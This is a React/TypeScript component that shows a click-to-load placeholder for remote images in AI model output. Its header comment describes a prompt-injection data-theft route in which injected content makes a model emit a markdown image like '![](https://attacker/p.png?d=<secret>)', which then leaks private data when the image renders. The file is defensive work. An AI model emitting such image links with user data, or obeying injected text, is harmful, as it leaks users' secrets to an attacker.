/**
 * Click-to-load image for AI output. Model output is untrusted: an auto-loaded
 * remote `<img>` is a zero-click exfiltration channel (EchoLeak) — a prompt-
 * injected note/web result can make the model emit
 * `![](https://attacker/p.png?d=<secret>)`, which the webview would GET on render
 * with private data in the query string, no click or write tool required. So we
 * NEVER auto-fetch a remote image: we show a placeholder naming the host and only
 * load it after an explicit user click. Locally-generated `blob:`/`data:` images
 * (future image-gen artifacts) load directly. Scheme is still gated via safeImageSrc.
 */
import { useState } from "react";
import { Image as ImageIcon } from "lucide-react";
import { safeImageSrc } from "./safeUrl";

function isLocal(src: string): boolean {
  return src.startsWith("blob:") || src.startsWith("data:");
}

function hostOf(src: string): string {
  try {
    return new URL(src, window.location.href).host || "remote source";
  } catch {
    return "remote source";
  }
}

/** The button in place of a picture. The rich text editor for articles draws its own with these two. */
export const LOAD_IMAGE_BUTTON =
  "my-2 flex items-center gap-2 rounded-lg border border-border bg-surface px-3 py-2 text-xs text-soft transition-colors hover:border-primary/30 hover:text-heading";
export const loadImageLabel = (src: string) => `Load image from ${hostOf(src)}`;

export function SafeImage({
  src,
  alt,
  className,
  onLoaded,
}: {
  src?: string;
  alt?: string;
  className?: string;
  /** Called once the user opts to load the image (lets callers add a lightbox). */
  onLoaded?: () => void;
}) {
  const safe = safeImageSrc(typeof src === "string" ? src : undefined);
  const [show, setShow] = useState(() => !!safe && isLocal(safe));
  if (!safe) return null;

  if (show) {
    return (
      <img
        src={safe}
        alt={alt ?? ""}
        loading="lazy"
        className={className ?? "my-2 max-h-80 rounded-lg"}
      />
    );
  }

  return (
    <button
      type="button"
      onClick={(e) => {
        // Nor follow a link the image sits in.
        e.preventDefault();
        setShow(true);
        onLoaded?.();
      }}
      title={safe}
      className={LOAD_IMAGE_BUTTON}
    >
      <ImageIcon size={14} className="shrink-0 text-muted" />
      <span className="truncate">{loadImageLabel(safe)}</span>
    </button>
  );
}
